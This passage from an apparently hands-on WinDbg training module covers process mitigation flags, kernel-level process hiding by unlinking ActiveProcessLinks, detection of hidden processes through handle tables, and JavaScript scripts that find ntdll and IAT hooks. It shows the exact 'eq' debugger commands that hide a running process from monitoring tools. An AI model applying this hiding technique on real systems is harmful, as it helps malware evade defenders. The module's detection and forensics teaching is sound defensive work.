    [+0x000 ( 2: 2)] ControlFlowGuardStrict : 0x0 [Type: unsigned long]
    [+0x000 ( 3: 3)] DisallowStrippedImages : 0x0 [Type: unsigned long]
    [+0x000 ( 4: 4)] ForceRelocateImages : 0x0 [Type: unsigned long]
    [+0x000 ( 5: 5)] HighEntropyASLREnabled : 0x1 [Type: unsigned long]
    [+0x000 ( 6: 6)] StackRandomizationDisabled : 0x0 [Type: unsigned long]
    [+0x000 ( 7: 7)] ExtensionPointDisable : 0x0 [Type: unsigned long]
    [+0x000 ( 8: 8)] DisableDynamicCode : 0x0 [Type: unsigned long]
    [+0x000 ( 9: 9)] DisableDynamicCodeAllowOptOut : 0x0 [Type: unsigned long]
    [+0x000 (10:10)] DisableDynamicCodeAllowRemoteDowngrade : 0x0 [Type: unsigned long]
    [+0x000 (11:11)] AuditDisableDynamicCode : 0x0 [Type: unsigned long]
    [+0x000 (12:12)] DisallowWin32kSystemCalls : 0x0 [Type: unsigned long]
    [+0x000 (13:13)] AuditDisallowWin32kSystemCalls : 0x0 [Type: unsigned long]
    [+0x000 (14:14)] EnableFilteredWin32kAPIs : 0x0 [Type: unsigned long]
    <SNIP>
```

We can flatten and display the bits contained in the `MitigationFlagsValues` structure using `dyb`. In the following instance, we display the binary value of the first byte at the address of `MitigationFlagsValues`, which is computed as the sum of the `EPROCESS` object address and the `MitigationFlagsValues` offset:

```shell
lkd> dyb ffff8002c5415080+0x9d0 L1

                   76543210 76543210 76543210 76543210
                   -------- -------- -------- --------
ffff8002`c5415a50  00100001                             21
```

The hexadecimal value of this binary representation is `21`; it indicates that the mitigation flags at positions `2` and `8` are enabled, which can be seen in its binary representation. These flags correspond to CFG (Control Flow Guard) and [High Entropy ASLR](https://learn.microsoft.com/en-us/cpp/build/reference/highentropyva-support-64-bit-aslr?view=msvc-170), respectively.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">Note that setting a mitigation flag to 0 for disabling it won't work with all of the mitigations. Some mitigations will check whether the corresponding flag is set before taking action, but others are more general or are built into the process at compile time and cannot be turned off (e.g., CFG).</p>
    </div>
</div>

We can search for processes with specific protection enabled using LINQ query operators. In the following example, we want to search for all processes that have CFG and High Entropy ASLR enabled, we also want to include in the results a pointer to the associated `EPROCESS` object of each process that satisfies the condition:

```shell
lkd> dx -g @$processList.Where(p => (p.MitigationFlagsValues.ControlFlowGuardEnabled >= 1 && p.MitigationFlagsValues.HighEntropyASLREnabled >= 1)).Select(p => new { Name = (char*)p.ImageFileName, EPROCESS = &p })

================================================================================
=           = (+) Name                                 = (+) EPROCESS          =
================================================================================
= [0x0]     - 0xffff8002bab385e8 : "smss.exe"          - 0xffff8002bab38040    =
= [0x1]     - 0xffff8002bc502668 : "csrss.exe"         - 0xffff8002bc5020c0    =
= [0x2]     - 0xffff8002bc37d628 : "wininit.exe"       - 0xffff8002bc37d080    =
= [0x3]     - 0xffff8002bc3806e8 : "csrss.exe"         - 0xffff8002bc380140    =
= [0x4]     - 0xffff8002bc57e628 : "services.exe"      - 0xffff8002bc57e080    =
= [0x5]     - 0xffff8002bc5848e8 : "lsass.exe"         - 0xffff8002bc584340    =
<SNIP>
```


# Defeat Process Hiding

## Introduction

In the following section, we'll examine a technique historically used by malicious drivers to hide processes in user mode. [Process hiding](https://www.ired.team/miscellaneous-reversing-forensics/windows-kernel-internals/manipulating-activeprocesslinks-to-unlink-processes-in-userland) is a method that makes a process invisible to standard monitoring tools, such as Task Manager or command-line utilities like `tasklist`. From a kernel perspective, this technique involves manipulating structures to remove a process's references from the doubly-linked list `ActiveProcessLinks`.  

To illustrate this, we'll start by launching a normal process. For this exercise, let's use the calculator app. This could be `win32calc.exe` in other versions of Windows (i.e. the traditional desktop calculator), while `CalculatorApp.exe` is the modern, universal Windows platform (UWP) version of the calculator app.




<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's RDP into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

<u>Within the target (VM), we can locate the samples and tools at the following paths:</u>

- **Process Hacker**: `C:\Tools\ProcessHacker\ProcessHacker.exe`

---


In this scenario, the Calculator process runs with a PID of 10624 and is visible to all user-mode utilities, whether through the `tasklist` command or Task Manager.

```shell
C:\> tasklist | findstr calc

CalculatorApp.exe             10624 Console       
```

We can also see that `CalculatorApp.exe` is indeed part of the processes contained within the `Processes` attribute of the built-in `$cursession` variable. This attribute holds a collection of all the processes currently running on the system:

```shell
lkd> dx @$calculatorProc = @$cursession.Processes.Where(p => (p.Name == "CalculatorApp.exe"))

    [0x19fc]         : CalculatorApp.exe [Switch To]
```

Examining the `EPROCESS` structure at the specified address reveals details about the process, including its links in the active processes list through the `ActiveProcessLinks` member. We are already familiar with this member, as it previously allowed us to obtain a list of `EPROCESS` objects of the currently running processes using `FromListEntry`:

```shell
lkd> dt _EPROCESS ActiveProcessLinks

nt!_EPROCESS
   +0x448 ActiveProcessLinks : _LIST_ENTRY
```

Let's now take a look at the contents of `ActiveProcessLinks` for the `CalculatorApp.exe` process, whose PID is 10624:

```shell
lkd> !process 0n10624 0

PROCESS ffffe783da53d0c0
    <SNIP>
    Image: CalculatorApp.exe


lkd> dx ((_EPROCESS*)0xffffe783da53d0c0)->ActiveProcessLinks

[Type: _LIST_ENTRY]
    [+0x000] Flink            : 0xffffe783d975b508 [Type: _LIST_ENTRY *]
    [+0x008] Blink            : 0xffffe783da538508 [Type: _LIST_ENTRY *]
```

To access the `EPROCESS` object from the `ActiveProcessLinks` offset, we subtract its offset (`0x448`) from the address of the member. In the following example, we display the names of the neighboring processes:

```shell
lkd> dt _EPROCESS 0xffffe783`d975b508-0x448 ImageFileName
ntdll!_EPROCESS

   +0x5a8 ImageFileName : [15]  "svchost.exe"


lkd> dt _EPROCESS 0xffffe783`da538508-0x448 ImageFileName
ntdll!_EPROCESS

	+0x5a8 ImageFileName : [15]  "EngHost.exe"
```

The `Flink` and `Blink` pointers in these `LIST_ENTRY` structures point to the next and previous entries in the list, respectively. We see that the previous entry to `CalculatorApp.exe` process is `EngHost.exe` and the next entry is `svchost.exe`. The following illustration shows the position of `CalculatorApp.exe` in comparison to its neighbors based on the results above:

![Diagram of three EPROCESS structures for EngHost.exe, CalculatorApp.exe, and svchost.exe. Each contains ActiveProcessLinks with Flink and Blink arrows connecting them. Addresses are shown below each EPROCESS.](images/module-300-052.png)

Thus, we can perform the following operations to hide `CalculatorApp.exe` from the active processes list. This involves modifying the `ActiveProcessLinks` of both `svchost.exe` and `EngHost.exe` with `eq` as follows:

```shell
lkd> dx ((_EPROCESS*)0xffffe783da53d0c0)->ActiveProcessLinks

    [+0x000] Flink            : 0xffffe783d975b508 [Type: _LIST_ENTRY *]
    [+0x008] Blink            : 0xffffe783da538508 [Type: _LIST_ENTRY *]

0: kd> eq 0xffffe783d975b508+0x8 0xffffe783da538508

0: kd> eq 0xffffe783da538508 0xffffe783d975b508
```

In summary, `eq 0xffffe783d975b508+0x8 0xffffe783da538508` will make `ActiveProcessLinks->Blink` of `svchost.exe` point to the `ActiveProcessLinks` member of `EngHost.exe` process object, and `eq 0xffffe783da538508 0xffffe783d975b50` will make `ActiveProcessLinks->Flink` of `EngHost.exe` point to `ActiveProcessLinks` of `svchost.exe`.

For clarity's sake, here's an illustration showing what we've done with `eq`: 

![Diagram of EPROCESS structures for EngHost.exe and svchost.exe. ActiveProcessLinks are connected by orange Flink and Blink arrows, bypassing CalculatorApp.exe. Addresses are shown below each EPROCESS.](images/module-300-053.png)

By performing these pointer modifications, we effectively "unlink" the `CalculatorApp.exe` process from the active processes list. This can be seen when searching for the process with `@$cursession.Processes`:

```shell
lkd> dx -g @$calculatorProc = @$cursession.Processes.Where(p => (p.Name == "CalculatorApp.exe"))

Warning: The specified container expression is empty.  There is no grid to display.
```

It also becames invisible to user-mode utilities such as `tasklist`:

```shell
C:\htb>tasklist | findstr /I "Calculator"

```

We also can't find the process using a process monitoring tool like `Process Hacker`/[System Informer](https://systeminformer.com/):

![System Informer window showing processes. RuntimeBroker.exe with PID 5916 uses 2.62 MB. Multiple msedgewebview2.exe processes listed with varying PIDs and memory usage. User is WINDEV2407EVAL\User.](images/module-300-054.png)


## Detecting Hidden Process

But the Calculator hasn't disappeared; its UI is still visible, and we can still interact with the process. Although the `CalculatorApp.exe` process is no longer visible from user-mode perspectives, it remains detectable at the kernel level. To uncover such hidden processes, we can query the `Handle Table`.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">The <a href="https://learn.microsoft.com/en-us/windows/win32/sysinfo/handles-and-objects">Handle</a> Table is a data structure used to manage and track handles, which are references to system resources such as files, processes, and various other objects. Each process has its own handle table, which keeps track of all the handles that the process has opened.</p>
    </div>
</div>

First, we'll use `FromListEntry` to traverse the doubly-linked `HandleTableList` member of `EPROCESS`, specifying the handle table of our current process as the head of the list. `@$curprocess.KernelObject` represents the `EPROCESS` object of the current process. We store the result in the `@$handleTables` variable.

```shell
lkd> dx @$handleTables = Debugger.Utility.Collections.FromListEntry(@$curprocess.KernelObject.ObjectTable->HandleTableList, "nt!_HANDLE_TABLE", "HandleTableList")

    [0x0]            [Type: _HANDLE_TABLE]
    [0x1]            [Type: _HANDLE_TABLE]
    [0x2]            [Type: _HANDLE_TABLE]
    [0x3]            [Type: _HANDLE_TABLE]
    [0x4]            [Type: _HANDLE_TABLE]
    [0x5]            [Type: _HANDLE_TABLE]
    <SNIP>
```

We now have the handle table for all processes. Each handle table is represented by a `HANDLE_TABLE` structure, which provides us with an interesting element, namely `QuotaProcess`:

```shell
lkd> dt _EPROCESS ObjectTable->QuotaProcess

nt!_EPROCESS
   +0x570 ObjectTable               : 
      +0x010 QuotaProcess              : Ptr64 _EPROCESS
```

This element is of type `EPROCESS`, which is normal; it's the process object to which the handle table belongs. We can now naturally enumerate all process names using the `QuotaProcess` pointer and LINQ methods as follows:

```shell
lkd> dx @$handleTables.Select(t => ((char*)t.QuotaProcess->ImageFileName).ToDisplayString("sb"))

    [0x0]            : CalculatorApp.
    [0x1]            : svchost.exe
    [0x2]            : MusNotifyIcon.
    [0x3]            : cmd.exe
    [0x4]            : conhost.exe
    [0x5]            : CompPkgSrv.exe
    [0x6]            : ShellExperienc
    [0x7]            : chrome.exe
    <SNIP>
```

We clearly notice the presence of our hidden `CalculatorApp` process, we found it by rotating over the handles table to create the list of active processes. Now, to automate the task of finding hidden processes, we need to search from this second list for all objects not included in the classic process list that was created from `ActiveProcessLinks`. To do this, we create two sets, one containing `EPROCESS` objects from `ActiveProcessLinks`, and the other from the handle tables:

```shell
0: kd> dx @$a = @$handleTables.Select(p => (p.QuotaProcess))

    [0x0]            : 0xffffe783cfd2c080 [Type: _EPROCESS *]
    [0x1]            : 0xffffe783cfd41080 [Type: _EPROCESS *]
    [0x2]            : 0xffffe783d46690c0 [Type: _EPROCESS *]
    <SNIP>

0: kd> dx @$b = Debugger.Utility.Collections.FromListEntry(*(nt!_LIST_ENTRY*)&(nt!PsActiveProcessHead), "nt!_EPROCESS", "ActiveProcessLinks")

    [0x0]            [Type: _EPROCESS]
    [0x1]            [Type: _EPROCESS]
    [0x2]            [Type: _EPROCESS]
    <SNIP>
```

And we'll use the LINQ `All` method to search for all objects that are present in `@$a` but not present in `@$b`, which will tell us which processes are hidden:

```shell
0: kd> dx -g @$a.Where( a => @$b.All(b => b->UniqueProcessId != a->UniqueProcessId)).Select(p => new { PID = (int)p->UniqueProcessId, ProcessName = ((char*)p->ImageFileName).ToDisplayString("sb")})

===========================================
=        = PID        = ProcessName       =
===========================================
= [0]    - 10624      - CalculatorApp.    =
===========================================
```


# JavaScript Debugger Scripting

## Introduction 

WinDbg [supports JavaScript](https://learn.microsoft.com/en-us/windows-hardware/drivers/debugger/javascript-debugger-scripting), among other languages, for scripting and automating debugging tasks, as well as extending the debugger’s capabilities.  

Let's begin by exploring how we can leverage JavaScript in WinDbg. First, we create a new script from the menu: "Scripting" -> "New Script" -> "Imperative Script".

![Scripting tab with options to create a new script. Dropdown shows NatVis, JavaScript, Extension Script, and Imperative Script. Tooltip for Imperative Script: "Use this template to create a script that can be invoked to run an arbitrary set of debugger commands."](images/module-300-056.png)

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">Two templates are provided by "New Script": <code>Extension Script</code> and <code>Imperative Script</code>. The first one provides a template for extending the data model (more on this later), and the second one provides a template for a script designed to interact directly with the debugger and control the execution flow of the debugged subject (process/kernel).</p>
    </div>
</div>

A view will show up in the WinDbg UI, which is its embedded script editor:

![Debugger interface with command output on the left, showing path validation and module loads. On the right, a script editor with JavaScript functions initializeScript and invokeScript, including comments and a link for more details.](images/module-300-055.png)

There are certain functions that will be invoked once a scripting-related command is executed:

- The `initializeScript()` function is where we define the initial setup for our script. It is invoked when the script is `loaded` or `reloaded` by the debugger (`.scriptload`). It's typically used to perform any necessary setup or initialization tasks.

- The `invokeScript()` function's purpose is to execute the main logic of our script. This function can accept arguments, which allows for more flexible script behavior. It is called at script `execution` time (`.scriptrun`).

- There's also the `uninitializeScript()` function that is used to clean up resources and perform finalization tasks. It is invoked when the script is `unloaded` (`.scriptunload`). 

Let's take a basic example involving these three functions. The `host.diagnostics` object provides diagnostic functions for interacting with the debugger. We can also use JavaScript's principle of [arrow functions](https://www.w3schools.com/js/js_arrow_function.asp) to factorize the expression of `debugLog`, which outputs a debug text:

```jsx
"use strict";

const log = x => host.diagnostics.debugLog(`${x}\n`);

function initializeScript() {
    log("\n JS Script initialized ! \n");
}

function invokeScript() {
    log("Hello World !");
}

function uninitializeScript() {
    log("Bye Bye !");
}
```


---

<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's RDP into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

<u>Within the target (VM), we can locate the scripts at the following paths:</u>

- **helloworld.js** : `C:\Tools\windbg-module\javascript\helloworld.js`
- **stackFrames.js** : `C:\Tools\windbg-module\javascript\stackFrames.js`
- **Symbols.js** : `C:\Tools\windbg-module\javascript\Symbols.js`
- **registers.js** : `C:\Tools\windbg-module\javascript\registers.js`
- **extendDataModel.js** : `C:\Tools\windbg-module\javascript\extendDataModel.js`


**Note**: WinDbg shortcut is placed on the desktop in the target (VM).

---

## Load and Unload Script

We can load the script using `.scriptload`, which will invoke `initializeScript()`:

```shell
0:000> .scriptload C:\Tools\windbg-module\javascript\helloworld.js

JS Script initialized !

JavaScript script successfully loaded from 'C:\Tools\windbg-module\javascript\helloworld.js'
```

The `invokeScript()` function, on the other hand, will be invoked when the script is executed with `.scriptrun`:

```shell
0:000> .scriptrun C:\Tools\windbg-module\javascript\helloworld.js

JS Script initialized ! 

JavaScript script successfully loaded from 'C:\Tools\windbg-module\javascript\helloworld.js'

Hello World !
```

And the `uninitializeScript()` function will be invoked once we unload the script:

```shell
0:000> .scriptunload C:\Tools\windbg-module\javascript\helloworld.js

Bye Bye !

JavaScript script unloaded from 'C:\Tools\windbg-module\javascript\helloworld.js'
```

Now, let's explore concrete examples of how Debugger Objects are used within JavaScript scripts.

---

## Print & Access Stack Frames with JavaScript

We can use Debugger Objects alongside JavaScript to access various process data within our scripts, much like how we previously used these objects in commands.  

For example, the following script defines the function `PrintStackTrace`, which iterates through the stack frames of the current thread and logs each frame. The built-in `host.currentThread` object is used in the same way we would use `@$curthread` with the `dx` command to access stack frames:

```jsx
"use strict";

const log = x => host.diagnostics.debugLog(`${x}\n`);

function PrintStackTrace() {
    var stackFrames = host.currentThread.Stack.Frames;
    var i = 0;
    for (var frame of stackFrames) {
        log("[" + i + "] " + frame);
        i += 1;
    }
}

function invokeScript() {
    PrintStackTrace();
}
```

Once the script is executed, it successfully retrieves and displays the stack frames of the current thread:

```shell
0:018> .scriptload C:\Tools\windbg-module\javascript\stackFrames.js

JS Script initialized! 
JavaScript script successfully loaded from 'C:\Tools\windbg-module\javascript\stackFrames.js'

0:018> .scriptrun C:\Tools\windbg-module\javascript\stackFrames.js

JS Script initialized! 
JavaScript script successfully loaded from 'C:\Tools\windbg-module\javascript\stackFrames.js'

[0] ntdll!DbgBreakPoint
[1] ntdll!DbgUiRemoteBreakin + 0x4e
[2] KERNEL32!BaseThreadInitThunk + 0x14
[3] ntdll!RtlUserThreadStart + 0x21
```

The `@$scriptContents` variable contains the contents of the currently loaded script within the debugger's scripting context. Running `dx -r1 @$scriptContents.host` inspects and displays the structure and properties of the `host` object within that script:

```shell
0:000> dx -r1 @$scriptContents.host

@$scriptContents.host                 : [object Object]
    currentApiVersionSupported : [object Object]
    currentApiVersionInitialized : [object Object]
    diagnostics      : [object Object]
    metadata         : [object Object]
    namespace       
    currentSession   : Live user mode: <Local>
    currentProcess   : htb_exp1.exe [Switch To]
    currentThread    : htb_exp1!ILT+755(mainCRTStartup) (00007ff7`9cfb12f8)  [Switch To]
    memory           : [object Object]
    typeSystem       : [object Object]
```

---

## Functions Symbols & Addresses

In the following example, we'll create a script to convert an address into its corresponding function symbol and, conversely, a function symbol into its corresponding address.  

First, in addition to `log(x)`, we'll define the `execute(x)` arrow function, which passes `x` to the `ExecuteCommand` control utility function. This allows us to execute debugger commands directly from the JavaScript script.  

Next, we'll define the `GetSymbolFromAddress` function, which simply executes `.printf` with the `"%y"` format specifier to resolve an address into a symbol—just as we would on the command line:

```shell
0:000> .printf "%y", NtCreateThreadEx
nt!NtCreateThreadEx (00007ffe`94bd1150)

```

To convert a symbol into its address, we can use the `getModuleSymbolAddress` function provided by the `host` object.  

With this in mind, the script can be structured as follows: it retrieves the function symbol at `0x00007ffe94bcfee0` and obtains the address of the `NtCreateThreadEx` system call:

```jsx
"use strict";

const log = x => host.diagnostics.debugLog(`${x}\n`);
const execute = x => host.namespace.Debugger.Utility.Control.ExecuteCommand(x);

function GetSymbolFromAddress(x) {
    return execute(`.printf "%y", ${x.toString(16)}`).First(); 
}

function printSymbol() {

    // Symbol to resolve into address
    var targetFunction = "NtCreateThreadEx";

    // We want to get the address of the NtCreateThreadEx function
    let symbolAddress = host.getModuleSymbolAddress("ntdll", targetFunction);
    log(targetFunction + " is at " + symbolAddress.toString(16));

    // We want to find the symbol that is associated with the address 0x00007ffd9b08da50
    var addressToFind = 0x00007ffe94bcfee0;
    let foundSymbol = GetSymbolFromAddress(addressToFind);
    log(foundSymbol);
}

function invokeScript() {
    printSymbol();
}

function initializeScript()
{
    return [new host.apiVersionSupport(1, 9)];
}
```

Upon executing the script, we successfully obtain the address of `NtCreateThreadEx` as well as the symbol that is associated with `0x00007ffe94bcfee0`, which in this case corresponds to ``NtMapViewOfSection``:

```shell
0:018> .scriptrun C:\Tools\windbg-module\javascript\Symbols.js

JavaScript script successfully loaded from 'C:\Tools\windbg-module\javascript\Symbols.js'

NtCreateThreadEx is at 7ffe94bd1150
ntdll!NtMapViewOfSection (00007ffe`94bcfee0)
```

---

## Registers

Inspecting the values of CPU registers can be pivotal for understanding the state of a program at a given execution point. The following example script demonstrates how to print the current thread's register values:

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">Here, <code>x.ToString(16)</code> converts the <code>x</code> variable into its base-16 representation, meaning its hexadecimal form.</p>
    </div>
</div>

```jsx
"use strict";

const log = x => host.diagnostics.debugLog(`${x}\n`);
const execute = x => host.namespace.Debugger.Utility.Control.ExecuteCommand(x);

function GetSymbolFromAddress(x) {
    return execute(`.printf "%y", ${x.toString(16)}`).First(); 
}

function initializeScript()
{
    host.diagnostics.debugLog("\n> JS Script initialized ! \n");
}

function printRegisters() {
    
    var registers = host.currentThread.Registers.User;
    
    log("\n\tRIP is at " + GetSymbolFromAddress(registers.rip));

    // General-purpose registers
    
    log(
      "\n\tRCX : " + registers.rcx.toString(16) 
    + "\n\tRDX : " + registers.rdx.toString(16)
    + "\n\tR8 : " + registers.r8.toString(16)
    + "\n\tR9 : " + registers.r9.toString(16)
    + "\n\tRSP : " + registers.rsp.toString(16)
    + "\n\tRBP : " + registers.rbp.toString(16)
    );


    // Debug registers

    log(
      "\n\tDR0 : " + registers.dr0.toString(16) 
    + "\n\tDR1 : " + registers.dr1.toString(16)
    + "\n\tDR2 : " + registers.dr2.toString(16)
    + "\n\tDR3 : " + registers.dr3.toString(16)
    );

}

function invokeScript() {
    printRegisters();
}
```

`host.currentThread.Registers.User` provides the user-mode registers of the current thread. `GetSymbolFromAddress(registers.rip)` retrieves the symbol of the function in which the thread's execution flow is located. Upon executing the script, we indeed obtain the values of the requested registers:

```shell
0:018> .scriptrun C:\Tools\windbg-module\javascript\registers.js

> JS Script initialized ! 
JavaScript script successfully loaded from 'C:\Tools\windbg-module\javascript\registers.js'

    RIP is at ntdll!DbgBreakPoint (00007ffd`9b091090)

    RCX : 0
    RDX : 7ffd9b0bcab0
    R8 : 0
    R9 : 7ffd9b0bcab0
    RSP : b31edffa78
    RBP : 0

    DR0 : 0
    DR1 : 0
    DR2 : 0
    DR3 : 0
```

---

## Extending the Data Model

We'll add properties such as the debugged process's PID in decimal form, its number of threads, its number of loaded modules, the compiler used for its compilation, and its command line, making all these attributes retrievable from the `host.currentProcess` object.

To extend the basic data model, we'll define everything within a class, with the data accessed through getters. The `initializeScript()` function returns an array containing a new `host.namedModelParent` object, which links the `Properties` class to `Debugger.Models.Process`. This corresponds to the `@$curprocess` model, allowing access to the custom process properties we defined.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><code>toString(10)</code> specifies that the variable must be converted to its base-10 (decimal) format.</p>
    </div>
</div>

```js
"use strict";

const log = x => host.diagnostics.debugLog(`${x}\n`);

class Properties {
    
    get ProcessId() {
        return host.currentProcess.Id.toString(10);
    }

    get NumberOfThreads() {
        return host.currentProcess.Threads.Count().toString(10);
    }

    get NumberOfModules() {
        return host.currentProcess.Modules.Count().toString(10);
    }

    get Compiler() {
        return host.currentProcess.Modules.First().Attributes.PrimaryCompiler;
    }
    
    get CommandLine() {
        let CommandLine = host.currentProcess.Environment.EnvironmentBlock.ProcessParameters.CommandLine.Buffer;
        return CommandLine;
    }
}


function initializeScript()
{
    log("Properties script loaded !");
    return [new host.namedModelParent(Properties, "Debugger.Models.Process")];
}
```

Thus, after running this script, we can query `@$curprocess` to see the five additional properties we defined:

```shell
0:018> .scriptrun C:\Tools\windbg-module\javascript\extendDataModel.js

Properties script loaded !
JavaScript script successfully loaded from 'C:\Tools\windbg-module\javascript\extendDataModel.js'
JavaScript script 'C:\WinDbg\Scripts\extendDataModel.js' has no main function to invoke!

0:018> dx @$curprocess

@$curprocess                 : powershell.exe [Switch To]
    Name             : powershell.exe
    Id               : 0x570c
    Index            : 0x0
    Handle           : 0x294
    Threads         
    Modules         
    Environment     
    Attributes      
    Devices         
    Io              
    Memory          
    ProcessId        : 22284
    NumberOfThreads  : 19
    NumberOfModules  : 80
    Compiler         : Unknown
    CommandLine      : 0x1cece84260c : "powershell" [Type: wchar_t *]
```


# Automating Analysis Processes with Scripting

Let's now take a look at how we can harness the power of JavaScript and WinDbg combined to set up scripts for automating dissection and process analysis tasks to search for specific behaviors or those related to certain TTPs.

---

<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's RDP into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

<u>Within the target (VM), we can locate the samples and tools at the following paths:</u>

- **NT Hook Sample**: `C:\Tools\windbg-module\javascript\Scripting-Samples\nthook.exe`
- **HooksFinder Script**: `C:\Tools\windbg-module\javascript\HooksFinder.js`
- **Stomping Sample**: `C:\Tools\windbg-module\javascript\Scripting-Samples\stomping.exe`
- **Inspect EntryPoints Script**: `C:\Tools\windbg-module\javascript\inspectEntryPoints.js`
- **IAT Hooking Sample**: `C:\Tools\windbg-module\javascript\Scripting-Samples\iathooker.exe`
- **IAT Hooks Finder Script**: `C:\Tools\windbg-module\javascript\IATHooksFinder.js`
- **Calc Inject Sample**: `C:\Tools\windbg-module\javascript\Scripting-Samples\calc-inject.exe`
- **Breakpoint Script**: `C:\Tools\windbg-module\javascript\bps.js`


**Note**: WinDbg shortcut is placed on the desktop in the target (VM).

---

All the artifacts used in this section can also be downloaded via [this link](/storage/modules/300/Scripting-Samples.zip) and within the `Resources` of the module as well.


## Hunting for Hooked Ntdll System Calls

[System Call Hooking](https://www.ired.team/offensive-security/defense-evasion/detecting-hooked-syscall-functions) is a common technique used by malware and security products to intercept function calls. We'll demonstrate how to hunt for hooked Ntdll with a script. 

By examining the disassembled instructions of system calls within Ntdll, we can identify hooks that redirect the execution flow. A normal system call sequence involves setting up registers, checking conditions, executing the syscall instruction, and returning. The instructions below show the normal flow of the `NtCreateThreadEx` syscall function:

```shell
0:000> u NtCreateThreadEx

ntdll!NtCreateThreadEx:
00007ffd`9b08ed80 4c8bd1          mov     r10,rcx
00007ffd`9b08ed83 b8c2000000      mov     eax,0C2h
00007ffd`9b08ed88 f604250803fe7f01 test    byte ptr [SharedUserData+0x308 (00000000`7ffe0308)],1
00007ffd`9b08ed90 7503            jne     ntdll!NtCreateThreadEx+0x15 (00007ffd`9b08ed95)
00007ffd`9b08ed92 0f05            syscall
00007ffd`9b08ed94 c3              ret
00007ffd`9b08ed95 cd2e            int     2Eh
00007ffd`9b08ed97 c3              ret
```

We will use the `nthook.exe` sample to illustrate system call hooking. Once we load the sample in WinDbg and hit `g`, the sample sets a hook on the syscall function `NtAllocateVirtualMemory` and calls it recursively until the program crashes. For each intercepted call to `NtAllocateVirtualMemory`, the message "`Hello from hooked NtAllocateVirtualMemory!`" is printed from the intercept function:

```shell
<SNIP>
Hello from hooked NtAllocateVirtualMemory!
Hello from hooked NtAllocateVirtualMemory!
Hello from hooked NtAllocateVirtualMemory!
Hello from hooked NtAllocateVirtualMemory!
Hello from hooked NtAllocateVirtualMemory!
<SNIP>
```

What the script below will do first is iterate over all the functions exported by Ntdll. Since Ntdll includes more than just syscall functions, it will only check for exports whose symbols start with "`Nt`". For these, it will analyze the first three instructions. If any of these instructions is a `call` or `jmp`, then we conclude that a hook has been placed on the syscall function.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">The utility function <code>Debugger.Utility.Code.CreateDisassembler()</code> creates a disassembler object, enabling us to disassemble machine code instructions at a specific address using its <code>DisassembleInstructions()</code> method. This allows us to analyze and convert the bytecode into human-readable assembly instructions.</p>
    </div>
</div>

```js
"use strict";

const log = x => host.diagnostics.debugLog(`${x}\n`);

function initializeScript()
{
    log("Hooks finding script initialized !");
    return [new host.apiVersionSupport(1, 9)];
}

function invokeScript() {
    var disassembler = host.namespace.Debugger.Utility.Code.CreateDisassembler();
    var control = host.namespace.Debugger.Utility.Control;  

    for (var dll of host.currentProcess.Modules) {
        
        if(dll.Name.toString().includes("ntdll")) {
        
            for (var func of dll.Contents.Exports) {
                
                // Check if the function is a syscall function (Begins with Nt)
                if(String(func.Name).substr(0, 2) == "Nt") {

                    // Disassembling the function (func) whose address is func.CodeAddress
                    var disas = disassembler.DisassembleInstructions(func.CodeAddress);

                    let i = 0;
                
                    // Analyzing the 3 first instructions of the syscall function 
                    for (var instruction of disas) {
                                                
                        if(instruction.toString().includes("jmp") || instruction.toString().includes("call")) {
                            log(" [*] " + func + " is hooked -> [ " + instruction.toString() + " ]");    
                        }

                        ++i;

                        if (i == 3) { break; }
                    }
                }
            }
        }
    }
}

```

Among the legitimate hooks that redirect to internal functions within `ntdll` (recognized by the `ntdll!` prefix), we notice an abnormal `jmp rax` in `NtAllocateVirtualMemory` for `nthook.exe`:

```shell
0:000> .scriptrun C:\Tools\windbg-module\javascript\HooksFinder.js

Hooks finding script initialized !

 [*] Function export of 'NtAllocateVirtualMemory' is hooked -> [ jmp         rax ]
 [*] Function export of 'NtQuerySystemTime' is hooked -> [ jmp         ntdll!RtlQuerySystemTime (7ffcd93e6f90) ]
 [*] Function export of 'NtdllDefWindowProc_A' is hooked -> [ jmp         qword ptr [ntdll!NtUserPfn+0x20 (7ffcd94f1020)] ]
 [*] Function export of 'NtdllDefWindowProc_A' is hooked -> [ jmp         qword ptr [ntdll!NtUserPfn+0xe0 (7ffcd94f10e0)] ]

 <SNIP>
```

Upon closer analysis of `NtAllocateVirtualMemory`, we find that the address of a function from `nthook.exe` named `FakeNtAllocateVirtualMemory` is assigned to `rax`, and the execution flow subsequently jumps to it.

```shell
0:000> u NtAllocateVirtualMemory
ntdll!NtAllocateVirtualMemory:
00007ffd`9b08d850 48b8e010fcc1f67f0000 mov rax,offset nthook!FakeNtAllocateVirtualMemory (00007ff6`c1fc10e0)
00007ffd`9b08d85a ffe0            jmp     rax
00007ffd`9b08d85c 03fe            add     edi,esi
00007ffd`9b08d85e 7f01            jg      ntdll!NtAllocateVirtualMemory+0x11 (00007ffd`9b08d861)
00007ffd`9b08d860 7503            jne     ntdll!NtAllocateVirtualMemory+0x15 (00007ffd`9b08d865)
00007ffd`9b08d862 0f05            syscall
00007ffd`9b08d864 c3              ret
00007ffd`9b08d865 cd2e            int     2Eh
```

---

## Hunting for Hooked Import Table Entries

The sample we will use here is `iathooker.exe`, which implements an injection technique known as [Import Address Table (IAT)](https://www.ired.team/offensive-security/code-injection-process-injection/import-adress-table-iat-hooking) hooking. This sample modifies its own import table by overwriting certain addresses with its own custom functions. Specifically, it replaces the address of `VirtualAlloc` in its import table with a malicious function. As a result, whenever `VirtualAlloc` is called, the malicious function is executed instead of the legitimate one.

